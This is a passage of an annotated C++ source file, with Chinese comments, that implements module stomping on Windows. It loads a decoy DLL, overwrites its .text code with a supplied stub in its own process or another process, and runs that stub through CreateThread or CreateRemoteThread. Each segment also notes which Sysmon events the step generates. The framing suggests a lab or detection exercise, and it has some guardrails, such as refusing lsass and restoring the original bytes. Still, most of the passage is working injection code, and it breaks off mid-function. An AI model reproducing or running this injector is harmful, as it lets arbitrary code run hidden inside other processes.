    if(dos->e_magic!=IMAGE_DOS_SIGNATURE) { why="MZ missing"; return false; }
// e_lfanew 须 ≥0x40、≤0x10000000 且留出完整 IMAGE_NT_HEADERS64 空间，防止恶意偏移导致越界读取。
    long lf = dos->e_lfanew;
    if(lf<0x40 || lf>0x10000000 || uint64_t(lf)+sizeof(IMAGE_NT_HEADERS64)>b.size()) { why="invalid e_lfanew"; return false; }
// 校验 PE\0\0 签名、AMD64 机器类型与 PE32+ 可选头 Magic(0x20B)，拒绝 32 位或非 PE 文件。
    const auto* nt = reinterpret_cast<const IMAGE_NT_HEADERS64*>(b.data()+lf);
    if(nt->Signature!=IMAGE_NT_SIGNATURE || nt->FileHeader.Machine!=IMAGE_FILE_MACHINE_AMD64 ||
       nt->OptionalHeader.Magic!=IMAGE_NT_OPTIONAL_HDR64_MAGIC) { why="not PE32+ AMD64"; return false; }
// 节数必须在 1..96 之间，且节表整体落在缓冲内，防止截断的节表被遍历。
    uint16_t ns = nt->FileHeader.NumberOfSections;
    if(ns==0 || ns>96) { why="invalid section count"; return false; }
    size_t so = size_t(lf)+sizeof(IMAGE_NT_HEADERS64);
    if(so+size_t(ns)*sizeof(IMAGE_SECTION_HEADER)>b.size()) { why="section table truncated"; return false; }
// 提取 SizeOfImage、SectionAlignment（为 0 时按 0x1000 兜底）与导出目录（索引 IMAGE_DIRECTORY_ENTRY_EXPORT）。
    o.img = nt->OptionalHeader.SizeOfImage;
    o.align = nt->OptionalHeader.SectionAlignment ? nt->OptionalHeader.SectionAlignment : 0x1000;
    o.exp_rva = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    o.exp_sz  = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].Size;
// 逐节按 40 字节节头遍历，拷贝 8 字节节名并补齐 NUL 后与目标节名比较。
    for(uint16_t i=0;i<ns;++i) {
        const auto* s = reinterpret_cast<const IMAGE_SECTION_HEADER*>(b.data()+so+i*sizeof(IMAGE_SECTION_HEADER));
        char nm[9] = {}; memcpy(nm,s->Name,8);
        if(strcmp(nm,sec)!=0) continue;
// 命中目标节后记录 VirtualAddress、Misc.VirtualSize、SizeOfRawData 与 PointerToRawData。
        o.rva=s->VirtualAddress; o.vsz=s->Misc.VirtualSize; o.rsz=s->SizeOfRawData; o.rptr=s->PointerToRawData;
// 计算内存映射跨度（VirtualSize 为 0 时取 SizeOfRawData），校验节 RVA 与跨度不越过 SizeOfImage。
        uint32_t vs = o.vsz ? o.vsz : o.rsz;
        uint32_t mapped = align_up(std::max(vs,o.rsz), o.align);
        if(o.rva==0 || uint64_t(o.rva)+mapped>o.img) { why="section range exceeds SizeOfImage"; return false; }
// fsz>0 时核对 PointerToRawData+SizeOfRawData 不越过文件末尾，防止读取磁盘外数据。
        if(fsz>0 && uint64_t(o.rptr)+o.rsz>fsz) { why="section raw data exceeds file size"; return false; }
// usable 取磁盘已初始化长度与按节对齐的虚拟长度之较小值，避免越界到未提交页或磁盘尾；为 0 则拒绝。
        o.usable = std::min(o.rsz, align_up(vs,o.align));
        if(!o.usable) { why="section usable size is zero"; return false; }
        return true;
    }
// 未找到目标节时写入「section not found: <节名>」并返回 false。
    why = std::string("section not found: ")+sec; return false;
}
```
条件：条件：见卡头前提；本段另需自备 `<DECOY_DLL>` 为完整 AMD64 PE32+ 文件且含 `.text` 节；`fsz>0` 时额外校验节原始数据不越过文件长度。
检测/噪声：检测/噪声：无独立行为，随主流程（自检、本进程/跨进程 stomp 与 Phantom 分支）触发；纯内存解析只读本地字节，不产生系统遥测事件。

### 8. 统一内存读取抽象、模块 PE 解析与跨进程导出解析

本段定义 `ReadFn` 函数指针及 `read_local`/`read_rem`（分别对应 `memcpy` 与 `ReadProcessMemory`），实现 `parse_pe_mem` 把本地或远程模块头拼装成连续缓冲后复用 `parse_pe`，以及 `export_remote` 按名字解析目标进程导出 RVA 并拒绝转发导出。输入为读函数、上下文与模块基址，输出 `PE` 或导出 RVA；读取失败、PE 结构不符或导出不存在/越界均返回 `false` 与原因，由调用方归 `E_VERIFY`/`E_INTERNAL`。

```cpp
// ModuleStomping.cpp 第 8/14 段：统一内存读取抽象、模块 PE 解析与跨进程导出解析
// ReadFn：统一内存读取回调签名，ctx 传递本地 nullptr 或远程 RCtx*；返回 true 表示读满 n 字节。
using ReadFn = bool (*)(uintptr_t, void*, size_t, void*);
// read_local：本进程读取实现，直接 memcpy；输入地址 a、目标 d、长度 n 与未使用 ctx，恒返回 true。
static bool read_local(uintptr_t a, void* d, size_t n, void*) { memcpy(d, reinterpret_cast<const void*>(a), n); return true; }
// RCtx：远程读取上下文，持有目标进程句柄与最后一次 Win32 错误码，供调用方做 E_PERM/E_INTERNAL 归类。
struct RCtx { HANDLE h; DWORD err; };
// read_rem：通过 ReadProcessMemory 读取目标地址；必须成功且 got==n，否则记录 GetLastError 并返回 false。
static bool read_rem(uintptr_t a, void* d, size_t n, void* c) {
    auto* rc = static_cast<RCtx*>(c); DWORD got=0;
    if(!ReadProcessMemory(rc->h,reinterpret_cast<LPCVOID>(a),d,DWORD(n),&got) || got!=n) { rc->err=GetLastError(); return false; }
    return true;
}
// parse_pe_mem：从已加载模块基址读取 DOS/NT 头并复用 parse_pe 解析。输入 fn/ctx/base/sec 与输出 o/why；
// 返回 true 表示模块节信息与磁盘 PE 一致可解析，false 时 why 给出读取或结构失败原因。
static bool parse_pe_mem(ReadFn fn, void* ctx, uintptr_t base, const char* sec, PE& o, std::string& why) {
// 先读 IMAGE_DOS_HEADER 并校验 MZ 与 e_lfanew 范围，失败的常见原因是目标进程不可读或模块已卸载。
    IMAGE_DOS_HEADER dos = {};
    if(!fn(base,&dos,sizeof(dos),ctx) || dos.e_magic!=IMAGE_DOS_SIGNATURE || dos.e_lfanew<0x40 || dos.e_lfanew>0x10000000)
        { why="cannot read DOS header from module"; return false; }
// 再读 IMAGE_NT_HEADERS64 并校验 PE 签名与节数 ≤96，拒绝无效 NT 头。
    IMAGE_NT_HEADERS64 nt = {};
    if(!fn(base+dos.e_lfanew,&nt,sizeof(nt),ctx) || nt.Signature!=IMAGE_NT_SIGNATURE || nt.FileHeader.NumberOfSections>96)
        { why="cannot read NT headers from module"; return false; }
// 组装连续缓冲：前 64 字节放 DOS 头并把 e_lfanew 重定位为 64，随后接 NT 头与节表，供 parse_pe 统一按偏移解析。
    // 组装连续缓冲：前 64 字节放 DOS 头并把 e_lfanew 重定位为 64，随后接 NT 头与节表，供 parse_pe 统一解析。
    size_t hlen = sizeof(IMAGE_NT_HEADERS64)+size_t(nt.FileHeader.NumberOfSections)*sizeof(IMAGE_SECTION_HEADER);
    std::vector<uint8_t> buf(64+hlen);
    memcpy(buf.data(),&dos,sizeof(dos)); LONG off=64; memcpy(buf.data()+0x3C,&off,4);
    if(!fn(base+dos.e_lfanew,buf.data()+64,hlen,ctx)) { why="cannot read section table"; return false; }
// 一次性读取 NT 头+全部节表（hlen 字节）；fsz=0 跳过磁盘文件范围校验；返回 parse_pe 的结果。
    return parse_pe(buf,0,sec,o,why);
}
// export_remote：跨进程按名字解析导出 RVA。输入目标句柄 h、模块基址 base、PE 元数据、导出名与输出 rva/why/err；
// 返回 true 表示找到非转发导出；false 表示导出目录缺失、读取失败、序数越界、转发导出或名字不存在。
// 跨进程按名字解析导出 RVA；拒绝转发导出（RVA 位于导出目录内）。
static bool export_remote(HANDLE h, uintptr_t base, const PE& pe, const std::string& name, uint32_t& rva, std::string& why, DWORD& err) {
    if(!pe.exp_rva || !pe.exp_sz) { why="no export directory"; return false; }
// 读取 IMAGE_EXPORT_DIRECTORY 并限制 NumberOfNames/NumberOfFunctions ≤65536，防止超大计数引发内存耗尽。
    IMAGE_EXPORT_DIRECTORY ed = {}; RCtx ctx{h,0};
    if(!read_rem(base+pe.exp_rva,&ed,sizeof(ed),&ctx) || !ed.NumberOfNames || ed.NumberOfNames>65536 || ed.NumberOfFunctions>65536)
        { err=ctx.err; why="read export dir failed"; return false; }
// 分别读取 AddressOfNames、AddressOfNameOrdinals 与 AddressOfFunctions 三个数组，任一短读即失败。
    std::vector<uint32_t> nm(ed.NumberOfNames), fn(ed.NumberOfFunctions); std::vector<uint16_t> ord(ed.NumberOfNames);
    if(!read_rem(base+ed.AddressOfNames,nm.data(),nm.size()*4,&ctx) ||
       !read_rem(base+ed.AddressOfNameOrdinals,ord.data(),ord.size()*2,&ctx) ||
       !read_rem(base+ed.AddressOfFunctions,fn.data(),fn.size()*4,&ctx)) { err=ctx.err; why="read export arrays failed"; return false; }
// 逐个读取导出名（最多 255 字节并强制 NUL 结尾）与目标名比较；不匹配则继续。
    for(uint32_t i=0;i<ed.NumberOfNames;++i) {
        char s[256] = {}; if(!read_rem(base+nm[i],s,sizeof(s),&ctx)) { err=ctx.err; why="read export name failed"; return false; }
        s[255]=0; if(strcmp(s,name.c_str())!=0) continue;
// 命中后先校验序数小于 NumberOfFunctions，再取函数 RVA。
        if(ord[i]>=ed.NumberOfFunctions) { why="ordinal out of bounds"; return false; }
        uint32_t f = fn[ord[i]];
// 若函数 RVA 落在导出目录区间 [exp_rva, exp_rva+exp_sz) 内则为转发导出，直接拒绝以免指向其他 DLL。
        if(f>=pe.exp_rva && f<pe.exp_rva+pe.exp_sz) { why="forwarder export rejected"; return false; }
        rva=f; return true;
    }
// 遍历完仍无匹配时写入「export not found」并返回 false。
    why="export not found"; return false;
}

```
条件：条件：见卡头前提；跨进程读取另需 `PROCESS_VM_READ` 权限；`export_remote` 要求导出表名称数与非 forwarded 函数数均 ≤65536，且名称字符串在 256 字节内可读。
检测/噪声：检测/噪声：本进程分支为纯内存读，无独立遥测；跨进程分支的 `ReadProcessMemory` 属于 Sysmon 10 可观测的进程内存访问，随主流程（run_remote）触发。

### 9. 清理守卫、页对齐与保护辅助

本段定义 `Guard`（代码页恢复守卫）与 `ModGuard`（`FreeLibrary` 守卫），并实现 `page_region`/`exec_prot`/`hex32`/`hexu`。`Guard::restore` 先临时恢复 `PAGE_READWRITE`、写回原字节、再恢复原保护，供正常收尾与异常/失败析构复用；`page_region` 把写入区间向上对齐到系统页边界，因为 `VirtualProtect(Ex)` 按整页生效且 `lpflOldProtect` 仅返回首页旧保护。

```cpp
// ModuleStomping.cpp 第 9/14 段：清理守卫、页对齐与保护辅助
// Guard：代码页恢复守卫。h 非空表示目标进程（VirtualProtectEx/WriteProcessMemory），否则本进程；
// a/len 为页对齐区间，oldp 为原保护，saved 保存原字节，armed 表示需要恢复。restore 返回 true 表示已恢复或无需恢复。
// 清理守卫：异常/失败时先临时设回 PAGE_READWRITE、恢复原字节，再恢复原保护；线程仍活跃时先 disarm。
struct Guard {
    HANDLE h=nullptr; uintptr_t a=0; size_t len=0; DWORD oldp=0; std::vector<uint8_t> saved; bool armed=false;
// restore：先 disarm 防重复恢复；临时切回 PAGE_READWRITE 以便写回原字节（tmp 接收旧保护）。
    bool restore(std::string& why) {
        if(!armed) return true; armed=false; DWORD tmp=0;
        BOOL okp = h ? VirtualProtectEx(h,reinterpret_cast<LPVOID>(a),len,PAGE_READWRITE,&tmp)
                     : VirtualProtect(reinterpret_cast<LPVOID>(a),len,PAGE_READWRITE,&tmp);
        if(!okp){ why="reprotect RW failed"; return false; }
// 按本进程/远程分别写回 saved 字节；远程路径必须核对实际写入字节数 w==saved.size()。
        bool okw=true;
        if(h){ DWORD w=0; okw=WriteProcessMemory(h,reinterpret_cast<LPVOID>(a),saved.data(),DWORD(saved.size()),&w) && w==saved.size(); }
        else memcpy(reinterpret_cast<void*>(a),saved.data(),saved.size());
// 恢复 oldp 原保护；字节写入或保护恢复任一失败即返回 false 与原因，由调用方记 cleanup.restored ERROR。
        BOOL okr = h ? VirtualProtectEx(h,reinterpret_cast<LPVOID>(a),len,oldp,&tmp)
                     : VirtualProtect(reinterpret_cast<LPVOID>(a),len,oldp,&tmp);
        if(!okw || !okr){ why="restore bytes or original protection failed"; return false; }
        return true;
    }
// 析构：若仍 armed 则静默尝试恢复（忽略原因），防止异常或未处理错误路径遗留已改写页。
    ~Guard(){ if(armed){ std::string ig; restore(ig); } }
};
// ModGuard：模块卸载守卫，持有 HMODULE；keep=true 时（等待超时且线程仍活跃）故意不 FreeLibrary。
// 正常路径与可恢复失败路径由析构自动释放模块引用，避免异常返回时遗留已加载的自备 DLL。
struct ModGuard { HMODULE h=nullptr; bool keep=false; ~ModGuard(){ if(h && !keep) FreeLibrary(h); } };
// page_region：把起始地址 a 向下对齐到页边界 start，并把长度 need 向上补齐到整页 len，供 VirtualProtect(Ex) 使用。
// 保护按整页生效，写点可能跨页：把写入区间向上对齐到页边界。
static void page_region(uintptr_t a, size_t need, uintptr_t& start, size_t& len) {
    SYSTEM_INFO si={}; GetSystemInfo(&si); uintptr_t p=si.dwPageSize;
    start = a & ~(p-1); len = size_t(((a-start)+need+p-1)/p*p);
}
// exec_prot：判断原保护是否为可执行组合（PAGE_EXECUTE_READ / READWRITE / WRITECOPY），非可执行节拒绝作为代码节写入。
// 返回 bool；这里不把 PAGE_EXECUTE（仅执行不可读）视为合法代码节，因为后续需 memcpy 读取与哈希对照。
static bool exec_prot(DWORD p) { return p==PAGE_EXECUTE_READ || p==PAGE_EXECUTE_READWRITE || p==PAGE_EXECUTE_WRITECOPY; }
// hex32/hexu：把 DWORD/uint32_t 格式化为 0x 前缀小写十六进制，供日志中退出码与 RVA 展示。
static std::string hex32(DWORD v) { char b[16]; snprintf(b,sizeof(b),"%lx",(unsigned long)v); return std::string("0x")+b; }
static std::string hexu(uint32_t v) { char b[16]; snprintf(b,sizeof(b),"%x",v); return std::string("0x")+b; }

```
条件：条件：见卡头前提；`Guard::restore` 要求 `armed=true` 时页对齐区域仍可访问且 `saved` 保存了原始字节；线程仍在执行该页时调用方须先 disarm，禁止恢复正在执行的代码页。
检测/噪声：检测/噪声：无独立行为，随主流程（run_local/run_remote 的清理与失败分支）触发；守卫仅在失败路径执行 `VirtualProtectEx`/`WriteProcessMemory`，`ModGuard` 析构调用 `FreeLibrary` 产生 Sysmon 7 的卸载时序。

### 10. 本进程 Module Stomping 流程（run_local）

`run_local` 串联本进程 stomp 全链：`LoadLibraryW` 加载诱饵 DLL → `parse_pe_mem` 核对已加载模块与磁盘 PE → 可选 `GetProcAddress` 定位导出入口 → 检查桩长度落在 `.text` 可用范围 → 记录写入前哈希 → `VirtualProtect(PAGE_READWRITE)` 并保存原字节 → `memcpy` 写桩 → `FlushInstructionCache` → `VirtualProtect(PAGE_EXECUTE_READ)` 并记录哈希差异 → `CreateThread` 或导出调用触发 → 等待并恢复。成功返回 0；超时且线程仍活跃时解除守卫并返回 2（`E_TIMEOUT`），其余按 `E_ARG`/`E_VERIFY`/`E_PERM`/`E_INTERNAL` 返回 1/2/3/4。

```cpp
// ModuleStomping.cpp 第 10/14 段：本进程 Module Stomping 流程（run_local）
// run_local：本进程 stomp。输入合并选项 o、桩字节 sc、诱饵文件字节 dll 与磁盘 PE 元数据 pef；
// 返回 0 成功，1/3 为参数/PE 校验失败，2/4 为运行期/权限失败；资源由 ModGuard 与 Guard 清理。
// 本进程 stomp：LoadLibraryW → PE 解析 → 页对齐保护 RW → memcpy → FlushInstructionCache → RX → 触发 → 恢复。
static int run_local(const Opt& o, const std::vector<uint8_t>& sc, const std::vector<uint8_t>& dll, const PE& pef) {
// LoadLibraryW 把自备 DLL 映射到当前进程；失败按 D02 分类写 load.fail 并返回 2/4。
    HMODULE m = LoadLibraryW(o.dll.c_str());
    if(!m){ DWORD e=GetLastError(); log_win("ERROR","load.fail",e,"LoadLibraryW failed"); return wrc(e); }
// ModGuard 立即接管模块句柄，之后任何提前返回都会自动 FreeLibrary（除非超时解除清理）。
    ModGuard mg{m,false}; uintptr_t base=reinterpret_cast<uintptr_t>(m);
// 解析已加载模块的 .text 节并与磁盘 PE 的 rva/rsz 对照，防止同名不同内容或映像节缓存命中导致误改。
    PE pem={}; std::string why;
    if(!parse_pe_mem(read_local,nullptr,base,".text",pem,why) || pem.rva!=pef.rva || pem.rsz!=pef.rsz){
        log_fail(3,"E_VERIFY","decoy.parsed","loaded module differs from decoy file or PE parse failed: "+why); return 3; }
// 默认触发点为 .text 起点 rva=pem.rva；--trigger export 时用 GetProcAddress 取导出地址并换算为相对基址的 RVA。
    uint32_t rva=pem.rva; // --trigger export 时改为导出入口 RVA
    if(o.trig=="export") {
        FARPROC fp=GetProcAddress(m,o.exp.c_str());
        if(!fp){ log_fail(1,"E_NOT_FOUND","decoy.parsed","export not found in loaded decoy"); return 1; }
        rva=uint32_t(reinterpret_cast<uintptr_t>(fp)-base);
    }
// 校验触发 RVA 不低于 .text 起点且桩整体落在 [pem.rva, pem.rva+pem.usable) 内，越界按 E_VERIFY(3) 拒绝。
    uint64_t end=uint64_t(pem.rva)+pem.usable;
    if(rva<pem.rva || uint64_t(rva)+sc.size()>end){
        log_fail(3,"E_VERIFY","write.fail","payload exceeds .text usable range"); return 3; }
// 计算页对齐写入区间，并取磁盘 .text 的 SHA-256 作为对照基线；写入前记录 mem==disk。
    uintptr_t at=base+rva, reg=0; size_t rlen=0; page_region(at,sc.size(),reg,rlen);
    std::string disk=sha256(dll.data()+pef.rptr,pef.usable);
    log_line("INFO","image.hash.before",0,"loaded image code page matches disk: mem="+
             sha256(reinterpret_cast<const void*>(base+pem.rva),pem.usable).substr(0,8)+" disk="+disk.substr(0,8));
// 切页保护到 PAGE_READWRITE 并保存 oldp；Guard 保存页对齐区域的原始字节并进入 armed 状态。
    DWORD oldp=0;
    if(!VirtualProtect(reinterpret_cast<LPVOID>(reg),rlen,PAGE_READWRITE,&oldp)){
        DWORD e=GetLastError(); log_win("ERROR","protect.fail",e,"VirtualProtect RW failed"); return wrc(e); }
    Guard g{nullptr,reg,rlen,oldp,{},false};
    g.saved.assign(reinterpret_cast<const uint8_t*>(reg),reinterpret_cast<const uint8_t*>(reg)+rlen);
    g.armed = true;
// 校验原保护可执行（拒绝把不可执行节当代码节），随后 memcpy 写桩并记录 write.ok 与字节数。
    if(!exec_prot(oldp)){ log_fail(3,"E_VERIFY","protect.fail",".text original protection is not executable"); return 3; }
    memcpy(reinterpret_cast<void*>(at),sc.data(),sc.size());
    log_line("INFO","write.ok",0,"stub written into loaded .text","",(long long)sc.size());
// 修改代码后刷新指令缓存；失败仅记 flush.warn 不中止（CPU 可能执行旧缓存指令）。
    // 修改代码后必须刷新指令缓存；失败只告警，不中止（CPU 可能执行旧缓存）。
    if(!FlushInstructionCache(GetCurrentProcess(),reinterpret_cast<LPCVOID>(at),sc.size()))
        log_line("WARN","flush.warn",0,"FlushInstructionCache failed",ec("E_INTERNAL","FlushInstructionCache",GetLastError()));
    else log_line("INFO","flush.ok",0,"instruction cache flushed");
// 把页保护降回 PAGE_EXECUTE_READ(0x20)，再记录写入后内存 .text 哈希与磁盘哈希的差异。
    DWORD tmp=0;
    if(!VirtualProtect(reinterpret_cast<LPVOID>(reg),rlen,PAGE_EXECUTE_READ,&tmp)){
        DWORD e=GetLastError(); log_win("ERROR","protect.fail",e,"VirtualProtect RX failed"); return wrc(e); }
    log_line("INFO","protect.ok",0,"protection changed: RW -> PAGE_EXECUTE_READ (0x20)");
    log_line("INFO","image.hash.mismatch",0,"loaded image code page diverges from disk: mem="+
             sha256(reinterpret_cast<const void*>(base+pem.rva),pem.usable).substr(0,8)+" disk="+disk.substr(0,8));
// thread 触发：CreateThread 以桩地址为入口与 lpParameter（x64 下 rcx 同为该地址，便于位置无关桩）。
    if(o.trig=="thread") {
        HANDLE t=CreateThread(nullptr,0,reinterpret_cast<LPTHREAD_START_ROUTINE>(at),reinterpret_cast<LPVOID>(at),0,nullptr);
        if(!t){ DWORD e=GetLastError(); log_win("ERROR","thread.create_fail",e,"CreateThread failed"); return wrc(e); }
        log_line("INFO","thread.created",0,"thread created at stomped .text");
// 等待 o.wait 毫秒；若超时且 GetExitCodeThread 仍为 STILL_ACTIVE，则禁止恢复正在执行的代码页与卸载 DLL，
// 解除 g/mg 清理守卫、关闭线程句柄并返回 2(E_TIMEOUT)，由靶场结束自建测试进程。
        DWORD w=WaitForSingleObject(t,o.wait), code=0;
        if(w==WAIT_TIMEOUT && GetExitCodeThread(t,&code) && code==STILL_ACTIVE) {
            log_line("WARN","thread.wait",2,"thread still active after timeout; skip restore and unload","E_TIMEOUT");
            g.disarm(); mg.keep=true; CloseHandle(t); return 2; // 不恢复正在执行的代码页
        }
// WaitForSingleObject 失败记 ERROR 并退出 2；正常结束读取退出码（非 0 记 WARN 但不改变成功返回）。
        if(w==WAIT_FAILED){ DWORD e=GetLastError(); log_line("ERROR","thread.wait",2,"WaitForSingleObject failed",ec("E_INTERNAL","WaitForSingleObject",e)); CloseHandle(t); return 2; }
        GetExitCodeThread(t,&code); CloseHandle(t);
        log_line(code==0?"INFO":"WARN","thread.exited",0,"thread exited: code="+hex32(code));
// export 触发：直接调用导出入口；CFG 位图/CET 影子栈可能阻断此间接调用并触发 fail-fast。
    } else { // 覆盖导出函数触发：CFG 位图/CET 影子栈可能阻断此间接调用
        reinterpret_cast<void (__stdcall*)()>(at)();
        log_line("INFO","thread.exited",0,"export stub returned");
    }
// 恢复原字节与原保护；失败记 cleanup.restored ERROR 并返回 2，成功返回 0 由 mg 析构 FreeLibrary。
    std::string why2;
    if(!g.restore(why2)){ log_fail(2,"E_INTERNAL","cleanup.restored",why2); return 2; }
    log_line("INFO","cleanup.restored",0,"original bytes and protection restored");
    return 0; // mg 析构 FreeLibrary
}

```
条件：条件：见卡头前提；本段另需 `<DECOY_DLL>` 已由 resolve 校验为非系统目录的绝对路径，且 `.text` 原保护具备可执行权限、`usable` 不小于桩长度；`--trigger export` 时导出须存在。
检测/噪声：检测/噪声：产生一次 Sysmon 7 `ImageLoaded`（原 DLL 哈希与签名不变）、`.text` 页保护 RW→RX 变更、内存代码页哈希与磁盘不符，以及 `CreateThread`（本进程，不产生 Sysmon 8）；ETW-TI 是否可见取决于保护提供程序与采集配置。

### 11. 跨进程 PEB Ldr 模块枚举与远程调用辅助

本段定义自定义 `PBI`（避免 `winternl.h` 冲突），实现 `peb_module` 沿 `PEB+0x18` → `PEB_LDR_DATA+0x10` → `InLoadOrderModuleList` 的 `LDR_DATA_TABLE_ENTRY` 枚举，按 `FullDllName` 不区分大小写匹配并返回 `DllBase`；`remote_call` 在目标进程用 `CreateRemoteThread` 调用 `kernel32.dll` 指定 API 并等待返回码。输入为目标句柄与匹配路径，输出模块基址或远程调用结果；枚举上限 2048 项，超时返回 2，API 未找到返回 3。

```cpp
// ModuleStomping.cpp 第 11/14 段：跨进程 PEB Ldr 模块枚举与远程调用辅助
// PBI：自定义 PROCESS_BASIC_INFORMATION 布局（x64 sizeof=0x30），仅使用 +0x08 的 PebBaseAddress；
// 其余字段保留占位以匹配 NtQueryInformationProcess(ProcessBasicInformation=0) 的写入布局。
// 跨进程：OpenProcess → 远程 LoadLibraryW → NtQueryInformationProcess(PEB) → 枚举 InLoadOrderModuleList
// 定位 DllBase → VirtualProtectEx/WriteProcessMemory/FlushInstructionCache/CreateRemoteThread → 恢复。
struct PBI { PVOID r1; PVOID peb; PVOID r2[2]; ULONG_PTR pid, ppid; }; // 自定义结构避免 winternl.h 冲突
// peb_module：按 FullDllName 枚举目标 PEB 加载模块。输入句柄 h、PEB 地址、期望宽字符路径 want 与输出 base；
// 返回 true 表示找到并写入 DllBase；false 表示读取失败、链表异常或最多 2048 项内未匹配。
static bool peb_module(HANDLE h, uintptr_t peb, const std::wstring& want, uintptr_t& base) {
    RCtx c{h,0}; uint8_t p[8]={}, head[16]={};
// PEB+0x18 取 PEB_LDR_DATA*；LDR+0x10 取 InLoadOrderModuleList 头（8 字节 Flink/Blink）。
    if(!read_rem(peb+0x18,p,8,&c)) return false; // PEB+0x18: PEB_LDR_DATA*
    uintptr_t ldr=0; memcpy(&ldr,p,8); if(!ldr || !read_rem(ldr+0x10,head,16,&c)) return false; // +0x10 InLoadOrderModuleList
    uintptr_t cur=0, first=0; memcpy(&cur,head,8); first=cur; if(!cur) return false;
// 从链表首项开始，最多遍历 2048 个 LDR_DATA_TABLE_ENTRY，遇到空指针或回到首项即终止。
    for(int n=0;n<2048;++n) {
        uint8_t e[0x78]={}; if(!read_rem(cur,e,sizeof(e),&c)) return false;
// 读取每项前 0x78 字节：+0x30 DllBase(8B)、+0x48 FullDllName.Length(2B) 与 +0x48+4 Buffer 指针。
        uintptr_t b=0, na=0; uint16_t nl=0;
        memcpy(&b,e+0x30,8); memcpy(&nl,e+0x48,2); memcpy(&na,e+0x48+4,8); // +0x30 DllBase, +0x48 FullDllName
// 仅当 DllBase 与名称指针非空且长度在 2..1024 字节时读取名称，避免非法地址解引用。
        if(b && na && nl>=2 && nl<=1024) {
            std::vector<uint8_t> nb(nl+2);
// 额外多读 2 字节并拷入 wchar_t 缓冲，规避未对齐的 16 位直接读取；大小写不敏感比较完整路径。
            if(read_rem(na,nb.data(),nb.size(),&c)) {
                std::wstring w(nl/2, L'\0'); memcpy(&w[0],nb.data(),nl); // 避免未对齐的 wchar_t 读取
                if(_wcsicmp(w.c_str(),want.c_str())==0) { base=b; return true; }
            }
        }
// 命中即写出 DllBase 返回 true；否则沿 +0x00 的 Flink 前进到下一节点。
        uintptr_t next=0; memcpy(&next,e,8); if(!next || next==first) break; cur=next;
    }
    return false;
}
// remote_call：在目标进程创建远线程调用 kernel32 导出。输入 h、导出名 api、参数 arg、等待毫秒与输出 code；
// 返回 0 成功，2 超时，3 导出解析失败，其余为 wrc(GetLastError())（2/4）；调用方负责记日志。
static int remote_call(HANDLE h, const char* api, uintptr_t arg, uint32_t wait, DWORD& code) {
// 从本进程已加载的 kernel32.dll 取目标 API 地址（如 LoadLibraryW/FreeLibrary），避免硬编码系统基址。
    HMODULE k=GetModuleHandleW(L"kernel32.dll"); FARPROC f=k?GetProcAddress(k,api):nullptr;
    if(!f) return 3;
// CreateRemoteThread 以该 API 为入口、arg 为唯一参数；创建失败按权限/内部错误返回 2/4。
    HANDLE t=CreateRemoteThread(h,nullptr,0,reinterpret_cast<LPTHREAD_START_ROUTINE>(f),reinterpret_cast<LPVOID>(arg),0,nullptr);
    if(!t) return wrc(GetLastError());
// 等待线程结束；超时读取当前退出码（调用方据此判断是否仍为 STILL_ACTIVE 并决定是否保留远程路径内存）。
    DWORD w=WaitForSingleObject(t,wait);
    if(w==WAIT_TIMEOUT){ GetExitCodeThread(t,&code); CloseHandle(t); return 2; }
// 等待失败记 GetLastError 分类；正常结束读取退出码到 code 并关闭线程句柄。
    if(w==WAIT_FAILED){ DWORD e=GetLastError(); CloseHandle(t); return wrc(e); }
    GetExitCodeThread(t,&code); CloseHandle(t); return 0;
}
```
条件：条件：见卡头前提；跨进程另需 `PROCESS_VM_READ` 与 `PROCESS_CREATE_THREAD` 权限；x64 PEB/LDR 偏移固定为 `+0x18` PEB_LDR_DATA、`+0x10` InLoadOrderModuleList、`+0x30` DllBase、`+0x48` FullDllName，仅适用于同架构 AMD64 目标。
检测/噪声：检测/噪声：无独立行为，随主流程（run_remote）触发；`ReadProcessMemory` 枚举 PEB 可被 Sysmon 10 记录，`CreateRemoteThread` 产生 Sysmon 8；不使用 `GetExitCodeThread` 回传 HMODULE 以免 32 位 DWORD 截断 x64 地址。

### 12. 跨进程 Module Stomping 流程（run_remote）

`run_remote` 完成跨进程全链：`OpenProcess`（掩码 0x143A）→ 关键系统进程名与 `IsWow64Process2` 原生 AMD64 校验 → `VirtualAllocEx`/`WriteProcessMemory` 写 DLL 绝对路径 → `CreateRemoteThread(LoadLibraryW)` → `NtQueryInformationProcess(ProcessBasicInformation)` 取 PEB → `peb_module` 定位 `DllBase` → 远程解析 `.text` 与可选导出 RVA → `VirtualProtectEx(RW)` → 保存原页并写桩 → `FlushInstructionCache` → `VirtualProtectEx(RX)` → 哈希对照 → `CreateRemoteThread` 于改写入口 → 等待 → `Guard::restore` → 可选远程 `FreeLibrary`。成功返回 0；超时且线程活跃时解除守卫返回 2（`E_TIMEOUT`），其余按 1/2/3/4 分类。

```cpp
// ModuleStomping.cpp 第 12/14 段：跨进程 Module Stomping 流程（run_remote）
// run_remote：跨进程 stomp。输入合并选项 o、桩 sc、诱饵文件字节 dll 与磁盘 PE pef；返回 0/1/2/3/4。
// ACC=0x143A：PROCESS_QUERY_INFORMATION|QUERY_LIMITED_INFORMATION|VM_READ|VM_WRITE|VM_OPERATION|CREATE_THREAD。
static int run_remote(const Opt& o, const std::vector<uint8_t>& sc, const std::vector<uint8_t>& dll, const PE& pef) {
    constexpr DWORD ACC = PROCESS_QUERY_INFORMATION|PROCESS_QUERY_LIMITED_INFORMATION|PROCESS_VM_READ|
                          PROCESS_VM_WRITE|PROCESS_VM_OPERATION|PROCESS_CREATE_THREAD; // 0x143A
    HANDLE h=OpenProcess(ACC,FALSE,o.pid);
// OpenProcess 失败按 D02 分类（拒绝访问含 PPL/受保护进程归 4/E_PERM）；PH 局部守卫确保提前返回也关闭句柄。
    if(!h){ DWORD e=GetLastError(); log_win("ERROR","load.fail",e,"OpenProcess failed"); return wrc(e); }
    struct PH { HANDLE h; ~PH(){ if(h) CloseHandle(h); } } ph{h};
// 关键进程名护栏：QueryFullProcessImageNameW 取路径并转小写，命中 lsass/csrss/smss/wininit/services/winlogon 则拒绝。
    wchar_t img[MAX_PATH+1]={}; DWORD il=MAX_PATH; // 关键进程名护栏（不按映像名批量操作）
    if(QueryFullProcessImageNameW(h,0,img,&il)) {
        std::wstring low(img,il); for(wchar_t& c:low) c=(wchar_t)towlower(c);
        const wchar_t* bad[]={L"\\system32\\lsass.exe",L"\\system32\\csrss.exe",L"\\system32\\smss.exe",
